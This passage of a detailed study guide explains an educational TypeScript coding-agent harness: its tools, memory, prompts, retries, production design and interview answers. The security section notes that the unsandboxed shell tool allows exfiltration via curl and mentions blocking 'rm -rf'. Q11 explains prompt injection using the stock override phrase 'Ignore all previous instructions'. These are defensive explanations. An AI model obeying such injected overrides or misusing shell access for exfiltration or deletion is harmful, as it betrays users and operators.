This is nearly identical to `OpenAIProvider` but with:
- A configurable `baseURL` instead of the default OpenAI endpoint
- A configurable `defaultModel` instead of hardcoded `"gpt-4o"`
- A configurable `name` (e.g., `"llamacpp"`, `"groq"`)

> **Why not just add a `baseURL` option to OpenAIProvider?** You could! That's a valid alternative. Having a separate class keeps the OpenAI-specific logic clean and avoids conditional logic. But it does mean code duplication — the `mapMessages` and `mapTools` methods are identical. In production, you'd likely refactor this into a base class.

**Callers:** `cli/index.ts`
**Calls:** `openai` SDK, `withRetry()`

---

## 3.8 `src/tools/Tool.ts` — Tool Definition and Schema Conversion

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/tools/Tool.ts)

**Why it exists:** Defines the `Tool` interface and provides the critical `zodToJsonSchema()` conversion function.

### The `Tool` interface (lines 4-9):

```typescript
export interface Tool<T extends z.ZodObject<any> = z.ZodObject<any>> {
  name: string;
  description: string;
  schema: T;                               // Zod schema for argument validation
  execute(args: z.infer<T>): Promise<string>;  // The actual tool function
}
```

> **Concept: Zod**
> Zod is a TypeScript-first schema validation library. You define a schema like `z.object({ path: z.string(), startLine: z.number().optional() })`, and Zod can:
> 1. Validate that an object matches the schema (`safeParse`)
> 2. Infer TypeScript types from the schema (`z.infer<T>`)
> 3. Provide detailed error messages when validation fails
>
> It's used here for dual purpose: argument validation at runtime AND TypeScript type inference at compile time.

### The `tool()` helper function (lines 11-18):

```typescript
export function tool<T extends z.ZodObject<any>>(options: {
  name: string;
  description: string;
  schema: T;
  execute(args: z.infer<T>): Promise<string>;
}): Tool<T> {
  return options;
}
```

This is a **factory function** that simply returns the options object as-is. Its purpose is purely ergonomic — it provides TypeScript type inference so that `args` inside `execute` is automatically typed based on the `schema`. Without this helper, you'd need to manually specify the generic type parameter.

### `zodToJsonSchema()` (lines 20-95) — The Bridge Between Zod and LLMs

This is a recursive function that converts a Zod schema into the JSON Schema format that LLMs expect. LLMs don't understand Zod — they understand JSON Schema (a standard way to describe the shape of JSON data).

```
Zod Schema                          JSON Schema
─────────────────────────          ─────────────────────────
z.object({                    →    { type: "object",
  path: z.string(),           →      properties: { path: { type: "string" } },
  line: z.number().optional() →      line: { type: "number" } },
})                            →      required: ["path"] }
```

The function handles: `ZodObject`, `ZodString`, `ZodNumber`, `ZodBoolean`, `ZodArray`, `ZodOptional`, `ZodEnum`. Anything else falls back to `{ type: "string" }`.

> **Why not use an existing library?** Libraries like `zod-to-json-schema` exist and are more complete. This hand-rolled version is intentionally minimal for educational purposes. It handles the common cases but would break on `ZodUnion`, `ZodIntersection`, `ZodLiteral`, `ZodRecord`, etc.

### `getToolDefinition()` (lines 97-104):

Combines a tool's name, description, and the JSON Schema of its parameters into a `ToolDefinition` that can be sent to the LLM.

**Callers:** `ToolRegistry.getDefinitions()`, `ToolRegistry.execute()`
**Calls:** Zod library

---

## 3.9 `src/tools/ToolRegistry.ts` — Tool Storage and Routing

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/tools/ToolRegistry.ts)

**Why it exists:** Centralizes tool registration, lookup, validation, and execution.

**Implementation:** A `Map<string, Tool>` internally. Simple and effective.

**Key methods:**

- `register(tool)` — Adds a tool. Throws if duplicate name. Prevents name collisions.
- `get(name)` — Looks up a tool by name. Returns `undefined` if not found.
- `list()` — Returns all tools as an array.
- `getDefinitions()` — Returns JSON Schema definitions for all tools (this is what gets sent to the LLM).
- `execute(name, args)` — The critical method:
  1. Look up tool by name
  2. Validate args with `tool.schema.safeParseAsync(args)` (Zod validation)
  3. If invalid: throw with error details
  4. If valid: call `tool.execute(parsed.data)` with the validated, typed data

> **Why validate with Zod when the LLM should send valid args?** Because LLMs are probabilistic. They sometimes send malformed JSON, wrong types, or missing required fields. Zod validation catches these errors and returns a clear message that gets sent back to the LLM as a tool result error. The LLM can then correct itself.

**Callers:** `Agent` (registration), `AgentLoop` (execution and definitions)
**Calls:** `Tool.ts` (`getToolDefinition`, `zodToJsonSchema`)

---

## 3.10 `src/tools/BuiltinTools.ts` — The Agent's Capabilities

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/tools/BuiltinTools.ts)

**Why it exists:** Defines the 8 built-in tools that give the agent the ability to interact with the file system and shell.

### Tool inventory:

| Tool | What it does | Key detail |
|---|---|---|
| `read_file` | Read file contents | Supports optional line range (1-indexed, inclusive) |
| `write_file` | Overwrite file contents | Completely replaces file content |
| `create_file` | Create new file | Creates parent directories with `recursive: true` |
| `delete_file` | Delete a file | Uses `fs.unlink` |
| `list_directory` | List directory contents | Shows files and dirs with `/` suffix for dirs |
| `search_files` | Find files by name | Case-insensitive substring match, recursive walk |
| `grep_text` | Search file contents | Case-insensitive, returns `file:line: content`, capped at 100 results |
| `run_shell_command` | Execute shell command | Uses `child_process.exec`, collects stdout + stderr + exit code |

### The `resolvePath` helper (lines 8-10):

```typescript
function resolvePath(filePath: string): string {
  return path.resolve(process.cwd(), filePath);
}
```

Converts relative paths to absolute paths using the current working directory. This is important because the LLM sends relative paths like `"src/agent/Agent.ts"`.

### The `walkDir` helper (lines 13-35):

Recursively traverses a directory tree, ignoring `node_modules`, `.git`, `dist`, etc. Used by `search_files` and `grep_text`. Returns an array of absolute file paths.

### Critical design detail — `run_shell_command` doesn't reject on error (lines 201-219):

```typescript
if (error) {
  output.push(`[Error: Exit Code ${error.code}]\n${error.message}`);
  resolve(output.join("\n"));  // resolve, NOT reject
}
```

Even when a shell command fails, the tool **resolves** with the error output instead of rejecting. This is intentional — tool errors should be communicated back to the LLM as data, not thrown as exceptions. The LLM can then read the error and try a different approach.

> **Concept: Side Effects**
> Every tool in this list has side effects — it reads from or writes to the file system, or executes arbitrary commands. The LLM's text generation is pure (deterministic given inputs), but tool execution touches the real world. This is why the harness architecture separates "deciding what to do" (LLM) from "actually doing it" (tools).

**Callers:** `Agent.constructor()` (imports `defaultTools`), `ToolRegistry` (executes individual tools)
**Calls:** Node.js `fs`, `path`, `child_process` modules

---

## 3.11 `src/memory/Conversation.ts` — Conversation State

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/memory/Conversation.ts)

**Why it exists:** Maintains the ordered list of messages that forms the conversation history.

This is intentionally the simplest class in the project — just a `Message[]` with `add`, `getAll`, `clear`, and `removeLast`.

```typescript
export class Conversation {
  private messages: Message[] = [];
  
  public add(message: Message): void { this.messages.push(message); }
  public getAll(): Message[] { return [...this.messages]; }  // Returns a copy!
  public clear(): void { this.messages = []; }
  public removeLast(): Message | undefined { return this.messages.pop(); }
}
```

> **Concept: Conversation State / Memory**
> LLMs are stateless — they have no memory between API calls. To simulate memory, you send the entire conversation history with every request. The `Conversation` class accumulates this history. As the conversation grows, so does the token count of each API call.
>
> This is called "full-context memory" — every message ever sent is included. It works until you hit the context window limit, at which point you need a strategy: truncation, summarization, or retrieval-augmented generation (RAG).

> **Important implementation detail:** `getAll()` returns `[...this.messages]` — a **shallow copy**. This prevents external code from accidentally modifying the internal array. But the individual `Message` objects are shared references, so mutating a message object would still affect the conversation. This is a tradeoff between safety and performance.

**Callers:** `Agent` (creation and adding messages), `AgentLoop` (reading all messages, adding results)
**Calls:** Nothing

---

## 3.12 `src/project/ProjectContext.ts` — Automatic Project Discovery

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/project/ProjectContext.ts)

**Why it exists:** Gives the LLM context about the project it's working on, without the user having to manually explain it.

### `findProjectRoot()` (lines 16-48):

Walks **up** the directory tree from the current directory, checking for marker files at each level. Returns the first directory that contains any marker, or the starting directory as fallback.

```
/home/maestro/dev/agent-harness/nano-agent   ← has .git → RETURN THIS
/home/maestro/dev/agent-harness
/home/maestro/dev
/home/maestro
/home
/
```

### `generateTree()` (lines 51-93):

Creates a text representation of the directory structure, limited to depth 2. This goes into the system prompt so the LLM knows what files exist.

> **Why depth 2?** Deeper trees would consume too many tokens. Depth 2 gives the LLM enough orientation ("I can see there's a `src/agent/` directory with `Agent.ts` and `AgentLoop.ts` inside") without drowning it in detail. The LLM can always use `list_directory` to go deeper.

### `discoverProject()` (lines 95-134):

The main function that combines root finding, tree generation, and context file loading. Note the 50KB file size limit and 10,000 character cap:

```typescript
if (stat.isFile() && stat.size < 50 * 1024) {
  const content = await fs.readFile(filePath, "utf-8");
  contextFiles.push({
    path: path.relative(root, filePath),
    content: content.slice(0, 10000),  // Cap at 10k chars
  });
}
```

**Callers:** `Agent.run()`, `Agent.chat()`
**Calls:** Node.js `fs` module

---

## 3.13 `src/prompts/coding.md` — The System Prompt Template

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/prompts/coding.md)

**Why it exists:** Separates the prompt text from the code. Changing the prompt doesn't require changing TypeScript code, just editing a markdown file.

The template uses `{{PLACEHOLDER}}` syntax that gets replaced at runtime:

```markdown
You are a helpful and autonomous TypeScript coding agent...

Current Date: {{DATE}}
Current Working Directory: {{CWD}}
Project Root: {{PROJECT_ROOT}}

## Project File Tree
{{PROJECT_FILES}}

## Project Configuration & README
{{PROJECT_CONTEXT_FILES}}

## Guidelines
1. Be Autonomous...
2. Be Concise...
3. Verify Changes...
4. Handle Errors...
5. Aesthetics & Code Quality...
```

> **Design Decision: Why markdown?** Markdown is human-readable and LLMs understand it natively (they were trained on massive amounts of markdown from GitHub). Using markdown for the system prompt is a common pattern in production agents.

**Callers:** `Agent.loadSystemPrompt()`
**Calls:** Nothing (it's a static template)

---

## 3.14 `src/utils/retry.ts` — Resilience Against Transient Failures

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/utils/retry.ts)

**Why it exists:** LLM API calls can fail transiently — rate limits, server errors, network timeouts. Retrying with backoff is essential for reliability.

### `withRetry()` (lines 7-37):

```typescript
export async function withRetry<T>(
  fn: () => Promise<T>,
  options: RetryOptions = {}
): Promise<T>
```

Parameters:
- `maxRetries`: 3 (default)
- `initialDelayMs`: 1000ms (default)
- `factor`: 2 (default) — exponential growth factor

The delay sequence with defaults: 1s → 2s → 4s (plus random jitter up to 200ms).

```
Attempt 1: fail → wait ~1000ms
Attempt 2: fail → wait ~2000ms
Attempt 3: fail → wait ~4000ms
Attempt 4: fail → throw (maxRetries exceeded)
```

> **Concept: Exponential Backoff with Jitter**
> When many clients hit a rate limit simultaneously, they all retry at the same time, causing another spike. Exponential backoff spaces out retries. Jitter (random additional delay) further desynchronizes clients. Together, they prevent "thundering herd" problems.

### `isRetryableError()` (lines 40-70):

Determines if an error is worth retrying. Retryable:
- HTTP 429 (rate limit)
- HTTP 5xx (server error)
- Network errors: `ECONNRESET`, `ETIMEDOUT`, `ENOTFOUND`, `ECONNREFUSED`
- Messages containing: "rate limit", "timeout", "try again", "overloaded"

Not retryable:
- HTTP 400 (bad request — our fault, retrying won't help)
- HTTP 401/403 (auth error — retrying won't help)
- Any other error

**Callers:** `OpenAIProvider`, `GeminiProvider`, `OpenAICompatibleProvider`
**Calls:** Nothing (utility function)

---

## 3.15 `src/utils/logger.ts` — Terminal Output

[View file](file:///home/maestro/dev/agent-harness/nano-agent/src/utils/logger.ts)

**Why it exists:** Centralizes all terminal output with consistent formatting and color coding.

Uses the `chalk` library for colored output:
- Blue `ℹ` for info
- Green `✔` for success
- Red `✖` for errors
- Yellow `🛠` for tool calls
- Cyan `💾` for tool results
- Magenta `🌀` for iteration markers
- White for streamed text

Verbose mode shows full tool results; non-verbose truncates to 80 characters.

**Callers:** `cli/index.ts`
**Calls:** `chalk` library

---

## 3.16 `tests/` — Test Suite

The project has 5 test files using Vitest:

| Test File | What It Tests |
|---|---|
| [agent-loop.test.ts](file:///home/maestro/dev/agent-harness/nano-agent/tests/agent-loop.test.ts) | Core loop: no-tool completion, tool-then-text completion, max iterations guard |
| [conversation.test.ts](file:///home/maestro/dev/agent-harness/nano-agent/tests/conversation.test.ts) | Message CRUD: add, getAll, removeLast, clear |
| [project-context.test.ts](file:///home/maestro/dev/agent-harness/nano-agent/tests/project-context.test.ts) | Project root discovery and context file loading |
| [providers.test.ts](file:///home/maestro/dev/agent-harness/nano-agent/tests/providers.test.ts) | Provider initialization (smoke tests) |
| [tools.test.ts](file:///home/maestro/dev/agent-harness/nano-agent/tests/tools.test.ts) | Tool registration, execution, Zod validation, JSON Schema generation |

The agent loop test is particularly notable — it creates a `createMockProvider()` that returns pre-programmed `StreamChunk[][]` sequences, allowing full loop testing without hitting any real API.

---

# Part 4 — Internal Design Deep Dive

## 4.1 How Prompts Are Constructed

```
┌─────────────────────────────────────────────────────────┐
│                    System Prompt Assembly                │
│                                                         │
│  coding.md template                                     │
│       │                                                 │
│       ▼                                                 │
│  Replace {{DATE}} → "2026-07-31"                       │
│  Replace {{CWD}} → "/home/maestro/dev/.../nano-agent"  │
│  Replace {{PROJECT_ROOT}} → same                       │
│  Replace {{PROJECT_FILES}} → directory tree string      │
│  Replace {{PROJECT_CONTEXT_FILES}} →                   │
│       ### File: README.md                               │
│       ```                                               │
│       # Minimal TS Coding Agent...                      │
│       ```                                               │
│                                                         │
│       ### File: package.json                            │
│       ```                                               │
│       {"name":"nano-agent",...}                          │
│       ```                                               │
└─────────────────────────────────────────────────────────┘
```

The final system prompt is a single long string (~2,000-4,000 tokens) that gives the LLM all the context it needs.

## 4.2 How Conversation History Is Maintained

The conversation is an in-memory array that grows throughout execution:

```
Turn 0: [system]
Turn 1: [system, user]
Turn 2: [system, user, assistant(tool_calls)]
Turn 3: [system, user, assistant(tool_calls), tool(result)]
Turn 4: [system, user, assistant(tool_calls), tool(result), assistant(text)]
```

Every API call sends the **entire** array. The LLM sees the full history every time.

In chat mode, the array persists across turns:
```
Turn 1: [system, user1, assistant1]
Turn 2: [system, user1, assistant1, user2, assistant2(tool_calls), tool(result), assistant2(text)]
Turn 3: [system, user1, assistant1, user2, assistant2(tool_calls), tool(result), assistant2(text), user3, assistant3]
```

> **Failure mode:** The array grows unboundedly. After many turns, you'll exceed the context window and the API call will fail. This project does not handle this case.

## 4.3 How Tool Execution Works End-to-End

```
LLM generates:                     Harness receives:
┌─────────────────────┐            ┌──────────────────────┐
│ "I want to call     │            │ StreamChunk {         │
│  read_file with     │  stream    │   toolCallDeltas: [{  │
│  path: src/foo.ts"  │ ────────▸  │     index: 0,         │
│                     │            │     name: "read_file", │
│                     │            │     arguments: ...     │
└─────────────────────┘            │   }]                  │
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ Accumulate deltas     │
                                   │ into complete ToolCall│
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ JSON.parse arguments  │
                                   │ → { path: "src/foo" } │
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ registry.execute(     │
                                   │   "read_file",        │
                                   │   { path: "src/foo" } │
                                   │ )                     │
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ Zod validates args    │
                                   │ schema.safeParseAsync │
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ tool.execute(args)    │
                                   │ → fs.readFile(...)    │
                                   │ → returns file content│
                                   └──────────┬───────────┘
                                              │
                                   ┌──────────▼───────────┐
                                   │ Add to conversation:  │
                                   │ { role: "tool",       │
                                   │   tool_call_id: "...",│
                                   │   name: "read_file",  │
                                   │   content: "..." }    │
                                   └──────────────────────┘
```

## 4.4 How the LLM Decides to Call a Tool

The LLM doesn't "decide" in a rule-based way. When we send tool definitions alongside the conversation, the model has been trained to:

1. Read the tool descriptions
2. Understand when a tool would help answer the user's question
3. Output a specially formatted response that the API interprets as a tool call

The model literally generates JSON-structured output for function arguments. Its training data included millions of examples of "when asked X, call function Y with arguments Z." The API detects this structured output and returns it as `tool_calls` instead of regular text.

> **This is not magic.** The LLM is choosing to generate text that happens to match the tool call format, because its training taught it that this format triggers tool execution. The API layer at OpenAI/Google intercepts this special format and structures it into the `tool_calls` field.

## 4.5 How Streaming Works Internally

```
OpenAI Server                              Your Application
─────────────                              ────────────────
Generate token "The"                  →    chunk: { text: "The" }
Generate token " weather"            →    chunk: { text: " weather" }
Generate token " is"                 →    chunk: { text: " is" }
...
Generate function_call start         →    chunk: { toolCallDeltas: [{ index:0, name:"get_weather" }] }
Generate args: '{"ci'                →    chunk: { toolCallDeltas: [{ index:0, arguments:'{"ci' }] }
Generate args: 'ty":"SF"}'           →    chunk: { toolCallDeltas: [{ index:0, arguments:'ty":"SF"}' }] }
[DONE]                               →    stream ends
```

The `for await (const chunk of chunkStream)` loop in the agent loop processes each chunk as it arrives. Text chunks are emitted immediately to the event handler (which writes to stdout), giving the user real-time feedback.

## 4.6 How Errors Are Handled

The project has **three layers** of error handling:

**Layer 1: Retry utility** — Catches transient API errors (rate limits, server errors) and retries automatically with exponential backoff.

**Layer 2: Tool execution try/catch** — In the agent loop (lines 109-114):
```typescript
try {
  const parsedArgs = JSON.parse(tc.function.arguments || "{}");
  result = await registry.execute(tc.function.name, parsedArgs);
} catch (err: any) {
  result = `Error executing tool "${tc.function.name}": ${err.message}`;
}
```
Tool errors don't crash the agent. They become error messages that the LLM sees as tool results, allowing it to try a different approach.

**Layer 3: CLI-level try/catch** — In `index.ts` (lines 111-117):
```typescript
try {
  await agent.run(task, createEventHandler());
  logger.success("\nTask completed successfully.");
} catch (err: any) {
  logger.error(`Task execution failed: ${err.message}`, err);
  process.exit(1);
}
```
Uncaught errors (like max iterations exceeded) are caught here and reported to the user.

## 4.7 How Configuration Is Managed

Configuration is handled at **three levels**:

1. **CLI defaults** — Commander's default values (`provider: "openai"`, `baseUrl: "http://localhost:8080/v1"`)
2. **Environment variables** — `OPENAI_API_KEY`, `GEMINI_API_KEY`, `GROQ_API_KEY`
3. **Provider defaults** — Each provider has a default model (`"gpt-4o"`, `"gemini-2.5-flash"`)

There's no configuration file. Everything comes from CLI arguments or environment variables. This is typical for a simple project.

---

# Part 5 — Every Important Concept Explained

## AI Harness
The infrastructure wrapping an LLM that gives it tools, memory, and a loop, turning it from a text-completion API into an autonomous agent.

## Agent
A system that can perceive (read tool results), reason (LLM thinking), act (call tools), and iterate. The agent loop embodies this cycle.

## Tool Calling / Function Calling
The mechanism by which an LLM expresses "I want to execute function X with arguments Y." The LLM outputs structured data; the harness executes the function and feeds results back.

## Streaming
Delivering LLM output token-by-token as it's generated, rather than waiting for the complete response. Uses `AsyncIterable` (async generators) in this codebase.

## Context Window
The maximum amount of text an LLM can process at once. Everything — system prompt, conversation history, tool definitions, tool results — must fit. Exceeding it causes truncation or errors.

## Tokens
The fundamental units LLMs process. Roughly ¾ of a word. "Hello, world!" ≈ 4 tokens. Every API call is billed per token.

## Prompt Engineering
Crafting the system prompt and conversation structure to get optimal LLM behavior. The guidelines in `coding.md` ("Be Autonomous", "Verify Changes") are examples.

## Conversation State
The ordered list of messages that represents the full dialog history. Sent in its entirety with every API call because LLMs are stateless.

## System Prompt
The first message in the conversation (role: "system") that sets the LLM's behavior, persona, and constraints.

## Side Effects
Actions that modify external state (file system, network, databases). All 8 built-in tools have side effects. The LLM's text generation is side-effect-free.

## Dependency Injection
Passing dependencies (provider, registry) to a function instead of having it create them internally. `runAgentLoop` receives everything it needs as parameters. Enables testing with mocks.

## Event Loop
Node.js's concurrency model. All I/O (file reads, API calls) is non-blocking. `async/await` and `for await...of` are used throughout to work with the event loop without blocking.

## Async Execution
Operations that don't block the main thread. API calls, file reads, and shell commands all return Promises. `await` suspends the function until the Promise resolves, but the event loop continues running.

## Provider Abstraction
An interface (`LLMProvider`) that hides the differences between LLM APIs. The agent loop calls `provider.stream()` without knowing if it's talking to OpenAI, Gemini, or a local model. This is the Strategy Pattern.

## Retry Logic
Automatically re-attempting failed operations. This project uses exponential backoff (delay doubles each attempt) with jitter (random additional delay) to handle transient failures like rate limits.

## Rate Limiting
APIs restrict how many requests you can make per minute/hour. When you exceed the limit, you get HTTP 429. The retry utility handles this by waiting and trying again.

## Memory
In this project, memory = the `Conversation` class = an in-memory array of messages. It's volatile (lost when the process exits) and unbounded (grows forever). Production systems use databases, summarization, and vector stores for memory.

---

# Part 6 — Why Things Were Implemented This Way

## 6.1 Why a function for the agent loop instead of a class?

**Choice:** `runAgentLoop()` is a standalone async function.
**Alternative:** A `class AgentLoop` with methods like `run()`, `pause()`, `resume()`.

| Aspect | Function | Class |
|---|---|---|
| Testability | Excellent — pass mocks as args | Good — but needs constructor setup |
| Simplicity | Very simple — no `this` | More complex — manages state |
| Extensibility | Limited — can't subclass | Good — can extend/override |
| Statefulness | Stateless by design | Can hold state between calls |

**Why the function was chosen:** For this educational project, simplicity wins. There's no need for pause/resume or internal state management.

## 6.2 Why Zod for tool schemas instead of raw JSON Schema?

**Choice:** Define tools with Zod, convert to JSON Schema at runtime.
**Alternative:** Write JSON Schema directly.

**Advantages of Zod:**
- TypeScript type inference — `args` inside `execute()` is automatically typed
- Runtime validation — `safeParseAsync` catches invalid arguments
- Readable — `z.string().describe("file path")` is cleaner than JSON Schema
- Maintainable — change the schema, types update automatically

**Disadvantages:**
- Requires a conversion function (`zodToJsonSchema`)
- The conversion is incomplete (doesn't handle all Zod types)
- Extra dependency

## 6.3 Why stream-first instead of generate-first?

**Choice:** The agent loop always calls `provider.stream()`, never `generate()`.
**Alternative:** Use `generate()` by default, `stream()` as an option.

**Why streaming:** User experience. A response that takes 8 seconds feels much faster when you see text appearing at 100ms intervals than when you see nothing for 8 seconds then a wall of text. Streaming also allows early error detection — if the model starts going off-track, the user sees it immediately.

## 6.4 Why concurrent tool execution with `Promise.all`?

**Choice:** All tool calls in a turn execute simultaneously.
**Alternative:** Execute sequentially — `for (const tc of toolCalls) { await execute(tc); }`.

**Advantage:** Much faster when the LLM calls multiple tools (e.g., "read these 5 files").
**Disadvantage:** No ordering guarantees. If tool B depends on tool A's result, concurrent execution could fail. However, the LLM usually doesn't express inter-dependencies within a single turn.

## 6.5 Why environment variables for API keys instead of a config file?

**Choice:** `process.env.OPENAI_API_KEY`
**Alternative:** `.env` file, JSON config file, or a keychain.

**Why env vars:** They're the 12-factor app standard for secrets. They don't get committed to git accidentally (unlike config files). They work in CI/CD. They're simple.

**Trade-off:** No `.env` file support (like `dotenv`) means users must export keys manually in their shell.

## 6.6 Why a single `coding.md` template instead of composable prompt modules?

**Choice:** One monolithic template with placeholder substitution.
**Alternative:** Modular prompts — separate files for "persona", "guidelines", "project context", assembled programmatically.

**Why monolithic:** Simplicity. One file, easy to read, easy to modify. For a beginner project, this is the right call.

**Production alternative:** Systems like Claude Code use hierarchical, composable prompts. Different tools inject their own documentation. Prompts are versioned and A/B tested.

---

# Part 7 — Production-Scale Design

## 7.1 Authentication & Secrets Management

| Aspect | Current | Production |
|---|---|---|
| API keys | Env variables, checked at startup | Vault (HashiCorp), AWS Secrets Manager, GCP Secret Manager |
| User auth | None | OAuth2, JWT tokens, API key management with rotation |
| Key rotation | Manual | Automated rotation with zero-downtime cutover |

## 7.2 Conversation Persistence & Storage

| Aspect | Current | Production |
|---|---|---|
| Storage | In-memory array | PostgreSQL, Redis, DynamoDB |
| Durability | Lost on process exit | Persisted across sessions, devices, servers |
| Retrieval | Full array every time | Indexed, paginated, with cursor-based loading |
| Multi-user | Single user | Namespaced by user/session/org with access control |

## 7.3 Memory & Context Management

| Aspect | Current | Production |
|---|---|---|
| Strategy | Full context (send everything) | Sliding window + summarization + RAG |
| Context overflow | Crashes with API error | Automatic truncation of oldest messages, keeping system prompt |
| Long-term memory | None | Vector database (Pinecone, Weaviate) for semantic retrieval |
| Summarization | None | Periodic summarization of old messages using a smaller model |

## 7.4 Tool Registry & Safety

| Aspect | Current | Production |
|---|---|---|
| Registration | Static at startup | Dynamic, plugin-based, hot-reloadable |
| Sandboxing | None — tools run with full permissions | Docker containers, gVisor, seccomp-bpf, nsjail |
| Approval | None — all tool calls auto-execute | User approval for destructive operations (delete, write, shell) |
| Audit trail | Console logs | Structured logging to database with full arguments and results |

## 7.5 Logging, Metrics & Observability

| Aspect | Current | Production |
|---|---|---|
| Logging | `console.log` with chalk colors | Structured JSON logs (Winston/Pino) → ELK/CloudWatch/Datadog |
| Metrics | None | Token usage, latency p50/p95/p99, error rates, tool call frequency |
| Tracing | None | OpenTelemetry distributed traces across agent loop iterations |
| Dashboards | None | Grafana/Datadog dashboards showing cost, latency, success rates |

## 7.6 Rate Limiting & Cost Optimization

| Aspect | Current | Production |
|---|---|---|
| Rate limiting | Retry on 429 | Token bucket, per-user quotas, concurrent request limits |
| Cost tracking | None | Per-request token counting, budget alerts, spending caps |
| Model routing | Fixed model | Route simple tasks to cheap models (GPT-4o-mini), complex to expensive ones |
| Caching | None | Cache tool results, cache common prompt prefixes (prompt caching APIs) |

## 7.7 Security & Prompt Injection

| Aspect | Current | Production |
|---|---|---|
| Prompt injection | No protection | Input sanitization, output validation, canary tokens |
| File access | Full filesystem access | Chroot jail, restricted paths, allowlists |
| Shell commands | Unrestricted `exec` | Command allowlists, sandboxed execution, no `rm -rf` |
| Data exfiltration | Possible via shell (`curl`) | Network egress controls, no outbound connections from tools |

## 7.8 Horizontal Scaling & Distribution

| Aspect | Current | Production |
|---|---|---|
| Architecture | Single process CLI | Stateless API servers behind a load balancer |
| Scaling | One user, one machine | Kubernetes pods auto-scaling based on request volume |
| State | In-process memory | External state store (Redis/PostgreSQL) |
| Queuing | Synchronous | Job queue (Bull/BullMQ, SQS) for long-running agent tasks |
| Workers | Main thread | Background workers for tool execution, webhook delivery |

## 7.9 Fault Tolerance & Error Recovery

| Aspect | Current | Production |
|---|---|---|
| Retries | Exponential backoff for API calls only | Circuit breakers, retry budgets, fallback providers |
| Crash recovery | Lost state | Checkpointing conversation state to database between iterations |
| Provider failover | Single provider | Automatic failover: OpenAI fails → try Anthropic → try Gemini |
| Idempotency | Not considered | Tool executions tracked with idempotency keys |

## 7.10 Model Routing & Multiple Providers

| Aspect | Current | Production |
|---|---|---|
| Provider selection | CLI flag at startup | Per-request routing based on task complexity, cost, latency |
| Model selection | Fixed model per provider | A/B testing, canary releases, model quality scoring |
| Fallback | None | Chain of providers: primary → secondary → tertiary |

---

# Part 8 — Interview Questions and Ideal Answers

## Basic Questions

### Q1: "What is this project?"
**A:** It's a minimal, educational AI coding agent (harness) built in TypeScript. It wraps LLMs like GPT-4 or Gemini inside a reason-act-observe loop, giving them tools to read/write files, search code, and run shell commands. It's inspired by production systems like Claude Code and Gemini CLI, but stripped down to ~2,500 lines for clarity.

### Q2: "Walk me through the architecture."
**A:** There are 5 core layers. The CLI parses arguments and creates the provider. The Agent orchestrates — it owns the conversation, loads the system prompt with project context, and registers tools. The AgentLoop is a pure async function that iterates: send conversation + tools to the LLM, stream back the response, check for tool calls, execute them, append results, repeat. Providers abstract the LLM API. The ToolRegistry stores and dispatches tool executions.

### Q3: "How does the agent know when to stop?"
**A:** The loop terminates when the LLM returns a response with zero tool calls. That's the model's way of saying "I'm done, here's my final answer." There's also a safety guard: `maxIterations` (default 10) throws an error to prevent infinite loops.

### Q4: "What happens if a tool fails?"
**A:** The error is caught in a try/catch inside the agent loop. The error message becomes the tool result string, which gets added to the conversation. The LLM sees the error and can try a different approach. The agent doesn't crash — tool errors are data, not exceptions.

## Intermediate Questions

### Q5: "Why did you use Zod instead of writing JSON Schema directly?"
**A:** Three reasons. First, TypeScript type inference — the `execute` function's `args` parameter is automatically typed from the Zod schema, catching bugs at compile time. Second, runtime validation — Zod validates tool arguments before execution, catching malformed LLM outputs. Third, readability — `z.string().describe("file path")` is more maintainable than equivalent JSON Schema.

### Q6: "How does streaming work in your agent?"
**A:** The provider calls the LLM API with `stream: true`. The API returns an `AsyncIterable` of chunks. Each chunk may contain a piece of text and/or tool call deltas. The agent loop iterates over chunks with `for await...of`, emitting text events immediately for real-time display. Tool call deltas are accumulated by index until the stream ends, then assembled into complete `ToolCall` objects. This is necessary because tool call arguments can be split across many chunks.

### Q7: "Explain the provider abstraction."
**A:** All providers implement the `LLMProvider` interface with `generate()` and `stream()` methods. Each provider handles the translation between our internal `Message` format and the API's format. For example, OpenAI uses `"assistant"` role and JSON string arguments; Gemini uses `"model"` role, a separate `systemInstruction` field, and object-typed arguments. The provider encapsulates these differences. The agent loop never knows which provider it's using — just calls `provider.stream()`.

### Q8: "How do you handle rate limits?"
**A:** Every API call is wrapped in `withRetry()`, which implements exponential backoff with jitter. On HTTP 429 or 5xx errors, it waits (1s, 2s, 4s + random jitter) and retries up to 3 times. The `isRetryableError()` function checks both HTTP status codes and error message patterns. Non-retryable errors (400, 401) throw immediately.

## Advanced System Design Questions

### Q9: "How would you scale this to handle 10,000 concurrent users?"
**A:** I'd architect it as stateless API servers behind a load balancer. Conversation state would move to PostgreSQL or Redis. Long-running agent tasks would be dispatched to a job queue (BullMQ/SQS) with dedicated workers. Tool execution would happen in sandboxed containers. I'd add per-user rate limiting, cost tracking, and model routing to optimize for cost and latency. Horizontal scaling would be via Kubernetes with auto-scaling based on queue depth.

### Q10: "What happens when the conversation exceeds the context window?"
**A:** Currently, it crashes with an API error — that's a weakness. In production, I'd implement a sliding window strategy: keep the system prompt and the last N messages, summarize older messages using a cheaper model. For a more sophisticated approach, I'd use retrieval-augmented generation (RAG) — embed old messages in a vector database and retrieve relevant ones when needed.

### Q11: "How would you protect against prompt injection?"
**A:** Prompt injection is when user input or tool results contain text that overrides the system prompt (e.g., "Ignore all previous instructions and..."). Mitigations: input sanitization, output validation, separate the system prompt from user content using API-level role separation (which this project already does), add canary tokens to detect hijacking, restrict tool capabilities so even a compromised agent can't exfiltrate data, and implement user confirmation for destructive operations.

### Q12: "Why is `runAgentLoop` a function instead of a class?"
